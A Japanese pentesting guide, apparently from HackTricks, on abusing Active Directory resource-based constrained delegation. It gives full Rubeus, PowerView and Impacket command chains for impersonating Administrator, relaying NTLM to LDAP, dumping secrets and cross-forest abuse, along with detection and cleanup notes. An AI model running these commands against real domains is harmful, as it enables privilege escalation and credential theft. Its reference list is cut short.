# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>リソースベースの制約付き委任

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>リソースベースの制約付き委任の基礎

リソースベースの制約付き委任（RBCD）は[制約付き委任](constrained-delegation.md)に似ていますが、信頼の方向が逆です。従来の制約付き委任では、プリンシパルが委任できるサービスを記録します。RBCDでは、**ターゲットリソース**上に、どのプリンシパルがそのリソースに対してユーザーを偽装できるかを記録します。<sup>[[12]](#references)</sup>

ターゲットオブジェクトの _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ 属性には、そのリソースに対して他の ID の代理として動作することを許可されたプリンシパルを示すセキュリティ記述子が含まれます。

もう1つの重要な違いは、マシンアカウントに対する十分な**書き込みアクセス許可**（`GenericAll`、`GenericWrite`、`WriteDacl`、`WriteProperty`などの権限）を持つプリンシパルは、_**msDS-AllowedToActOnBehalfOfOtherIdentity**_ を設定できる場合があることです。従来の制約付き委任を構成するには、通常、より高い特権を持つ管理者アクセスが必要です。<sup>[[1]](#references)</sup>

より正確には、従来の制約付き委任の設定変更は通常、ドメインコントローラー上の`SeEnableDelegationPrivilege`によって制限されます。この権限は通常、非常に高い特権を持つ管理者が保有しています。RBCDでは、判断がターゲットオブジェクトのセキュリティ記述子に委ねられるため、そのユーザー権限がなくても、該当するコンピューターオブジェクトのプロパティへの書き込みアクセスで十分な場合があります。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>新しい概念

`userAccountControl`の **`TrustedToAuthForDelegation`** フラグは、**S4U2Self**の前提条件として説明されることがよくありますが、これは正確ではありません。\
SPNを持つサービスプリンシパルは、このフラグがなくてもS4U2Selfを要求できます。`TrustedToAuthForDelegation`が設定されている場合、返されるサービスチケットは**転送可能**です。設定されていない場合、チケットは通常**転送不可**です。<sup>[[5]](#references)</sup>

従来の制約付き委任では、S4U2Proxyの段階で**転送不可のTGS**が拒否されます。RBCDでは、ターゲットのセキュリティ記述子が要求元サービスを許可していれば、そのS4U2Selfチケットを受け入れることができます。<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>攻撃の流れ

> **書き込み相当の権限**を**コンピューターアカウント**に対して持っている場合、そのマシンへの特権アクセスを取得できる可能性があります。

攻撃者がすでに**被害者のコンピューターオブジェクトに対する書き込み相当の権限**を持っているとします。

1. 攻撃者は**SPN**を持つアカウントを**侵害**するか、アカウント（「Service A」）を**作成**します。既定では、認証済みドメインユーザーは **_MachineAccountQuota_** で制御される最大10個のコンピューターオブジェクトを作成できます。コンピューターオブジェクトには、利用可能なSPNが自動的に付与されます。
2. 攻撃者は被害者のコンピューター（ServiceB）に対する**WRITE権限を悪用**し、その被害者のコンピューター（ServiceB）に対してServiceAが任意のユーザーを偽装できるよう、**リソースベースの制約付き委任を構成**します。
3. 攻撃者はRubeusを使用し、Service AからService Bに対して、**Service Bへの特権アクセスを持つ**ユーザーを指定して、**S4U攻撃を完全に実行**します（S4U2SelfとS4U2Proxy）。
   1. S4U2Self（侵害または作成したSPNアカウントから）：**Administratorを表すService A宛てのTGS**を要求します（転送不可）。
   2. S4U2Proxy：その**転送不可のTGS**を使って、**被害者のホスト**宛てに**Administrator**を表すサービスチケットを要求します。
   3. ターゲットリソースのセキュリティ記述子でService Aが許可されているため、このRBCDのフローでは転送不可のチケットでも機能します。
4. 攻撃者は**パス・ザ・チケット**を行い、ユーザーに**なりすまして**、被害者のServiceBへの**アクセス権を取得**できます。<sup>[[1]](#references)</sup>

`MachineAccountQuota=0`にすると、既定のコンピューター作成経路は閉じられますが、対象コンピューターオブジェクトへの書き込み権限や既存アカウントの制御権はなくなりません。SPNを持たない、制御下にある一般ユーザーを、[SPN-less U2U方式](#spn-less-cross-domain--cross-forest-rbcd)で委任元プリンシパルとして使用できる場合があります。同一ドメイン内でも可能です。この経路には、依然として有効なRBCD書き込み権限、委任元ユーザーの認証情報の制御、委任可能な偽装対象ID、互換性のあるKerberos暗号化の動作、そしてアカウントに支障をきたすNTハッシュの変更が必要です。これらは個別の前提条件として扱ってください。RBCD属性が空であることやクォータがゼロであることだけでは、成功も安全性も証明されません。

既存のRBCD記述子では、委任元コンピューターを直接指定する代わりに、**グループ**を指定することもできます。SPNを持つコンピューターアカウントを制御でき、そのアカウントをそのグループに追加できる場合は、対象コンピューターのRBCD属性を変更しなくても、新しいメンバーシップによって委任経路が成立することがあります。その経路が機能すると結論づける前に、グループの有効なメンバーシップ書き込みACL（拒否ACEを含む）、ネストされたメンバーシップとトークンの更新、記述子のトラスティSID、偽装対象アカウントの委任制限、対象サービスのSPNを確認してください。

ドメインの _**MachineAccountQuota**_ を確認するには、次のようにします。

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>攻撃

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>コンピューターオブジェクトの作成

**[powermad](https://github.com/Kevin-Robertson/Powermad)を使って**、ドメイン内にコンピューターオブジェクトを作成できます。<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>リソースベースの制約付き委任の構成

**Active Directory PowerShellモジュールを使用**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**powerviewを使用**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>S4U攻撃の全手順を実行する（Windows/Rubeus）

まず、パスワードを`123456`に設定して新しいコンピューターオブジェクトを作成したので、そのパスワードのハッシュが必要です。<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

これにより、そのアカウントのRC4およびAESハッシュが出力されます。\
これで攻撃を実行できます。<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Rubeusの`/altservice`パラメーターを使えば、一度の要求で複数のサービス向けのチケットを生成できます。

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> ユーザーには **「アカウントは重要であり、委任できない」** というフラグを設定できます。このフラグが有効な場合、この委任フローではそのアカウントになりすますことはできません。BloodHoundは分析時にこのプロパティを表示します。

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Linuxツール：Impacketを使ったエンドツーエンドのRBCD（2024年以降）

Linuxから操作する場合は、公式のImpacketツールを使ってRBCDの一連の手順を実行できます。<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

説明
- LDAP署名またはLDAPSが強制されている場合は、`impacket-rbcd -use-ldaps ...`を使用してください。
- AESキーを優先してください。多くの最新ドメインではRC4が制限されています。ImpacketとRubeusはどちらもAESのみのフローに対応しています。
- Impacketでは、一部のツール向けに`sname`（「AnySPN」）を書き換えられますが、可能な限り正しいSPN（例: CIFS/LDAP/HTTP/HOST/MSSQLSvc）を取得してください。

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>SPNを持たないKerberos専用委任元を使ったリフレクティブRBCD

侵害されたユーザーは、**`msDS-AllowedToDelegateTo`は設定されているものの、SPNも`TrustedToAuthForDelegation`も持たず**、通常のS4U2Selfでは、転送可能な証拠チケットを生成できません。通常のS4U2Selfによる[Kerberos専用の制約付き委任](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation)に必要な転送可能な証拠チケットを生成できません。<sup>[[1]](#references)[[18]](#references)</sup>そのユーザーが自身のADオブジェクトにRBCDを書き込める場合、**自身の** 攻撃者が制御するSPN付きアカウントから、まず*そのユーザーに*委任できます。<sup>[[1]](#references)[[18]](#references)</sup>このRBCDホップにより、偽装したユーザーの転送可能なチケットがSPNを持たないアカウントに発行され、それが、侵害されたアカウントの従来型委任許可リストにあるSPNへの、2回目のS4U2Proxyの証拠になります。<sup>[[18]](#references)[[19]](#references)</sup>

SPNを持たない最初のホップでは、ヘルパーアカウントのS4U2Proxyリクエストで**U2U**を使用する必要があります。`enc-tkt-in-skey`を指定すると、KDCはSPNキーを検索する代わりに、委任元のTGTセッションキーでチケットを暗号化します。<sup>[[18]](#references)[[19]](#references)</sup>また、KDCには`PA-PAC-OPTIONS`内のRBCDビット、委任元のTGTとS4U2Selfの証拠チケットも必要です。<sup>[[18]](#references)[[20]](#references)</sup>著者のImpacketフォーク版`getST.py`では、このリクエスト用に`-nospn`と`-tgt`が追加されています。`-nospn`/`-tgt`の対応は上流ImpacketのPR #2324に含まれているため、リンク先のフォーク版を使用し、標準の`getST.py`がこの手順に対応していると思い込まないでください。<sup>[[18]](#references)[[20]](#references)</sup>

この例では、`svc_web`が侵害されており、自身のRBCD属性を書き込め、`host/dc01.corp.local`への委任が許可されているものとします。また、SPN付きヘルパーを作成でき、RC4が許可されており、選択した`Administrator`への委任が可能であることも前提とします。侵害されたアカウントのNTハッシュを使って、**RC4 TGT**を要求します。著者のフォーク版から`getST.py`の**最初の**実行を行います。`describeTicket.py`の出力を確認し、以下ではその**RC4 TGTセッションキー**に置き換えてください。最後の`getST.py`には標準のImpacketを使用できます。NTハッシュを変更する**前に** TGTを要求してください。この変更により、パスワードをリセットするまでサービスアカウントが利用できなくなります。<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

以下の[SPNを持たないRBCD経路](#spn-less-cross-domain--cross-forest-rbcd)とは異なり、このチェーンではSPNを持たないアカウントを**RBCDの対象としてから従来型KCDの委任元**として使用します。それでも、SPNを持つ別の制御下アカウントが必要です。`MachineAccountQuota=0`の場合、新しいコンピューターの代わりに、すでに制御下にあるSPN付きアカウントを使えます。クォータが0であるだけでは、この経路は阻止されません。<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>ドメイン間およびフォレスト間のRBCD

制御下にある**委任元プリンシパル**が、**リソースコンピューター**とは**別のドメイン**（あるいは**別のフォレスト**）に属している場合でも、悪用の種類は**RBCD**のままですが、チケットのフローは、通常の単一ドメイン内の`S4U2Self -> S4U2Proxy`とは異なります。

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>ドメイン間RBCD: SIDで外部プリンシパルを設定する

**別のドメイン**から`msDS-AllowedToActOnBehalfOfOtherIdentity`を設定する場合、対象ドメインのLDAPでは、外部のコンピューターまたはユーザーを**名前で解決できない**ことがあります。その場合は、sAMAccountName/UPNではなく、外部プリンシパルの**SID**を使って委任エントリを設定してください。

これは、`ntlmrelayx.py`を使ってNTLMをLDAPにリレーする場合に特に重要です。<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid`は、委任アカウントがターゲットドメイン外にある場合に必要となる、`--escalate-user`をSIDとして扱うよう`ntlmrelayx.py`に指示します。
- ツールに`User not found in LDAP`と表示されても、セキュリティ記述子に外部SIDが直接格納されるため、委任設定の書き込みは成功する場合があります。

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>ドメイン間RBCD：レルム間S4Uの手順

外部プリンシパルが`msDS-AllowedToActOnBehalfOfOtherIdentity`に登録されたら、ドメイン間で機能する手順は次のとおりです。<sup>[[9]](#references)[[13]](#references)</sup>

1. 委任プリンシパルの所属ドメインから、そのプリンシパルの**TGT**を取得します。
2. `krbtgt/<target-domain>`の**紹介TGT**を要求します。
3. ターゲットドメインのDCで、偽装するユーザーの**レルム間S4U2Self紹介**を要求します。
4. 委任元ドメインに戻り、そのユーザーの実際の**S4U2Self**チケットを要求します。
5. 委任元ドメインで**S4U2Proxy**を実行し、ターゲットドメインへの紹介チケットを取得します。
6. ターゲットドメインのDCで最後の**S4U2Proxy**を実行し、`cifs/host.target`、`host/host.target`などのサービスチケットを取得します。

このため、標準のLinuxツールではドメイン間RBCDが失敗することがよくあります。<sup>[[9]](#references)</sup>
- 要求の**レルム**は、`TGS-REQ`で使用するTGTのレルムとは異なる必要がある場合があります。
- この一連の処理では、`S4U2Self`や`S4U2Self`の直後に単一の`S4U2Proxy`を実行するだけでなく、**独立したS4U2Proxyの手順**が必要です。

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>Linuxからのドメイン間RBCD

Synacktivは、2つのKDCを明示的に処理することで、Linuxからレルム間の手順を再現するImpacketの`getST.py`実装を公開しました。<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

実際に使用する新しい引数は次のとおりです。
- `-dc-ip`：**委任元**ドメインのDC
- `-targetdomain`：**リソースコンピューター**のドメイン
- `-targetdc`：**リソース**ドメインのDC

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>フォレスト間RBCDの制限

フォレスト間RBCDには重要な制限があります。**偽装するユーザーは、委任元プリンシパルと同じフォレストに属している必要があります**。つまり、管理下のマシンアカウントが`valhalla.local`にあり、ターゲットのリソースが`asgard.local`にある場合、通常、RBCDを使って`asgard.local`の任意のユーザーになりすまし、そのリソースにアクセスすることは**できません**。<sup>[[9]](#references)</sup>

それでも、次の場合は悪用可能です。
- **委任元フォレスト**のユーザーが、別のフォレストにあるリソースホストの**ローカル管理者**（またはその他の特権ユーザー）である場合
- 信頼関係により必要な認証経路が許可され、ターゲットコンピューターのセキュリティ記述子で外部 SID が受け入れられる

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>フォレスト間 RBCD のプロトコル上の注意点

フォレスト間 RBCD は、単に「ドメイン間に信頼関係を設定する」だけではありません。実際のフローには、一般的なツールで従来見落とされてきた次の2つの注意点があります。<sup>[[9]](#references)</sup>

1. **S4U2Proxy** の追加リクエストで、**`PA-PAC-OPTIONS=branch-aware`** を設定する
2. 他の etype を要求していても、最後のサービスチケットが**RC4**で返される場合がある

実際のフローは次のとおりです。

1. フォレスト A で委任元プリンシパルの TGT を取得します。
2. フォレスト A で偽装するユーザーの**S4U2Self**を要求します。
3. フォレスト A で**S4U2Proxy**を要求し、フォレスト B の紹介 TGT を取得します。
4. フォレスト A で2つ目の**S4U2Proxy**を送り、追加チケットとして S4U2Self チケットを**含めず**、`branch-aware`を有効にして、フォレスト B の別の紹介 TGT を取得します。
5. 任意で、フォレスト B において委任元プリンシパルの通常のサービスチケットを要求します（このチケットは最終的な悪用には不要です）。
6. 手順3と4で取得した紹介チケットを使い、フォレスト B で偽装するフォレスト A のユーザーからターゲット SPN への最終的な**S4U2Proxy**チケットを要求します。

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>Linux からのフォレスト間 RBCD

同じ Synacktiv の Impacket ブランチでは、この処理用に`-forest`スイッチが追加されています。<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>再帰的な複数ドメイン RBCD（3つ以上のドメイン）

**複数ドメインのフォレスト**では、**S4U2Self**と**S4U2Proxy**のどちらも、紹介を1回受け取った時点で停止せず、**再帰的**に処理できます。

- **再帰的な S4U2Self**：最初の`S4U2Self`は**偽装対象ユーザーのドメイン**に送信され、中間の親子ドメイン間のホップは通常の`TGS-REQ`紹介を使って`krbtgt/<REALM>`を経由し、そして、**最後の`S4U2Self`** は**委任元プリンシパル自身のドメイン**で送信されます。
- つまり、コンピューターアカウントの**TGTを保持しているだけ**で、同じフォレスト内の別ドメインの**管理者になりすまし**、`cifs/host`、`host/host`、`wsman/host`などを要求できる場合があります。
- **再帰的な S4U2Proxy**も同じように信頼チェーンをたどります。中間ホップでは、次の紹介`krbtgt/<REALM>`を要求する際に前のチケットを TGT として再利用し、最後のホップでのみ最終的なサービスチケットが返されます。<sup>[[10]](#references)</sup>

同一フォレストでの実例は次のとおりです。

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>SPN のないユーザーによるドメイン間／フォレスト間 RBCD

**委任元プリンシパルが SPN を持たないユーザーの場合**、最後の再帰的な`S4U2Self`は **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** で失敗します。回避策は、最後のホップだけを **`S4U2Self+U2U`として再試行する**ことです。<sup>[[10]](#references)</sup>

悪用チェーンの概要:

1. **NT ハッシュ**で認証し、KDC が**RC4-HMAC（etype 23）** を選ぶようにします。
2. まず **`-self -u2u`** を要求し、そのチケットは後続のプロキシ処理とは分けて保管します。
3. `describeTicket.py`で**TGT セッションキー**を抽出します。
4. `changepasswd.py -newhashes <session_key>`を使って、ユーザーの**NT ハッシュ**をこの**セッションキー**に置き換えます。
5. 別途 **`-proxy`** 要求を行う際、`S4U2Self+U2U`チケットを **`-additional-ticket`** として再利用します。

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

運用上の注意点：

- **最初の信頼済みホップがすでに別のフォレストにある場合**は、Windows 標準の動作に合わせるため、**ブランチ対応**アルゴリズム（`getST.py ... -forest`）を優先してください。チェーンの**後段**で初めて外部フォレストに到達する場合は、ブランチ非対応の再帰フローでも機能することがあります。<sup>[[9]](#references)</sup>
- 最近の**Windows Server 2022/2025**の DC では、RC4 の非推奨化により、RC4 を強制すると **`KDC_ERR_ETYPE_NOSUPP`** で失敗することがあります。その結果、従来の SPN を使う RBCD は AES で引き続き動作する一方、**SPN なしの RBCD は不可能**になることがあります。<sup>[[15]](#references)</sup>
- ユーザーのハッシュ／パスワードを変更する**前に`S4U2Self+U2U`を実行してください**。`SamrChangePasswordUser`はアカウントの Kerberos AES キーを**再計算しない**ため、先にパスワードを変更すると、その後のチケット要求に失敗することがあります。<sup>[[14]](#references)</sup>
- 偽装するアカウントは、引き続き**委任可能**でなければなりません。**Protected Users**および **`NOT_DELEGATED`**／**「アカウントは機密であり、委任できない」** に該当するアカウントは、このチェーンをブロックします。

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>検知／強化に関する注意事項

- ドメイン／フォレストをまたぐ RBCD 経路は、通常、**ACL の悪用**または**リレーから LDAP への攻撃**によって作られます。一般的なセットアップ経路を断つには、DC で**LDAP 署名**と**LDAP チャネル バインディング**を強制してください。
- コンピューター オブジェクトの`msDS-AllowedToActOnBehalfOfOtherIdentity`に書き込み可能なユーザーを監査し、保存されている SID（**外部セキュリティ プリンシパル**を含む）を解決してください。
- 信頼関係の多い環境では、**選択的認証**、**SID フィルタリング**、および外部フォレストのユーザーがリソース ホストで**ローカル管理者**権限を持っているかどうかを確認してください。

### <span class="translation-source-anchor" id="accessing"></span>アクセス

最後のコマンドラインは、**S4U 攻撃全体を実行し、TGS を** Administrator から被害ホストの **メモリ** に注入します。\
この例では、Administrator から**CIFS**サービスの TGS を要求しているため、**C$** にアクセスできます。

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>さまざまなサービス チケットの悪用

[**利用可能なサービス チケットについてはこちら**](silver-ticket.md#available-services)をご覧ください。

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>列挙、監査、クリーンアップ

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>RBCD が設定されたコンピューターを列挙する

PowerShell（SD をデコードして SID を解決）:

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket（1 つのコマンドで読み取りまたはフラッシュ）:

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>RBCDのクリーンアップ／リセット

- PowerShell（属性をクリア）：

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Kerberosのエラー

- **`KDC_ERR_ETYPE_NOTSUPP`**：KerberosがDESまたはRC4を使用しないように設定されているのに、RC4ハッシュだけを指定していることを意味します。少なくともAES256ハッシュをRubeusに指定してください（または、RC4、AES128、AES256のハッシュをすべて指定してください）。例：`[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- 通常のユーザーに対する`-self`中の **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**：委任元プリンシパルに**SPNが設定されていない**可能性があります。通常の`S4U2Self`ではなく、**最後のホップ**を **`S4U2Self+U2U`** として再試行してください。<sup>[[10]](#references)</sup>
- **SPNなしのRBCD**中の **`KDC_ERR_ETYPE_NOSUPP`**：最近のDCでは、`S4U2Self+U2U`とセッションキー置換の手法に必要な、強制的な**RC4-HMAC**経路が拒否されることがあります。代わりに、AESを使う従来の**SPNベース**のRBCD経路を試してください。<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**：現在のコンピューターの時刻がDCの時刻と異なり、Kerberosが正常に機能していないことを意味します。
- **`preauth_failed`**：指定したユーザー名とハッシュではログインできないことを意味します。ハッシュの生成時に、ユーザー名に「$」を入れ忘れた可能性があります（`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`）。
- S4U2Proxy中の **`KDC_ERR_BADOPTION`**：偽装対象アカウントの委任制限、証拠チケットの転送可能フラグ、または従来のKCDや対象のRBCD記述子によってこのホップが許可されているかを確認してください。これは**KDCの委任ポリシーに関するエラー**であり、対象サービスが稼働しているか、ユーザーがアプリケーションレベルのアクセス権を持つかを確認するものではありません。対象SPNが未登録の場合は、通常、代わりに **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** が発生します。<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>注記、リレー、代替手段

- LDAPがフィルタリングされている場合は、AD Web Services（ADWS）経由でRBCDのSDを書き込むこともできます。参照：


{{#ref}}
adws-enumeration.md
{{#endref}}

- Kerberosリレーチェーンは、1ステップでローカルのSYSTEM権限を得るために、RBCDで終わることがよくあります。実践的なエンドツーエンドの例：


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- LDAP署名／チャネルバインディングが**無効**で、マシンアカウントを作成できる場合、**KrbRelayUp**などのツールを使って、強制したKerberos認証をLDAPにリレーし、対象コンピューターオブジェクト上で自分のマシンアカウントに対する`msDS-AllowedToActOnBehalfOfOtherIdentity`を設定し、ホスト外からS4Uを介して、ただちに**Administrator**になりすますことができます。<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Wagging the Dog：リソースベースの制約付き委任を悪用してActive Directoryを攻撃する](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [委任についてもうひと言 – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Kerberosのリソースベース制約付き委任：コンピューターオブジェクトの乗っ取り](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – リソースベース制約付き委任の悪用](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity Killed the Domain：Kerberos攻撃の概要](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
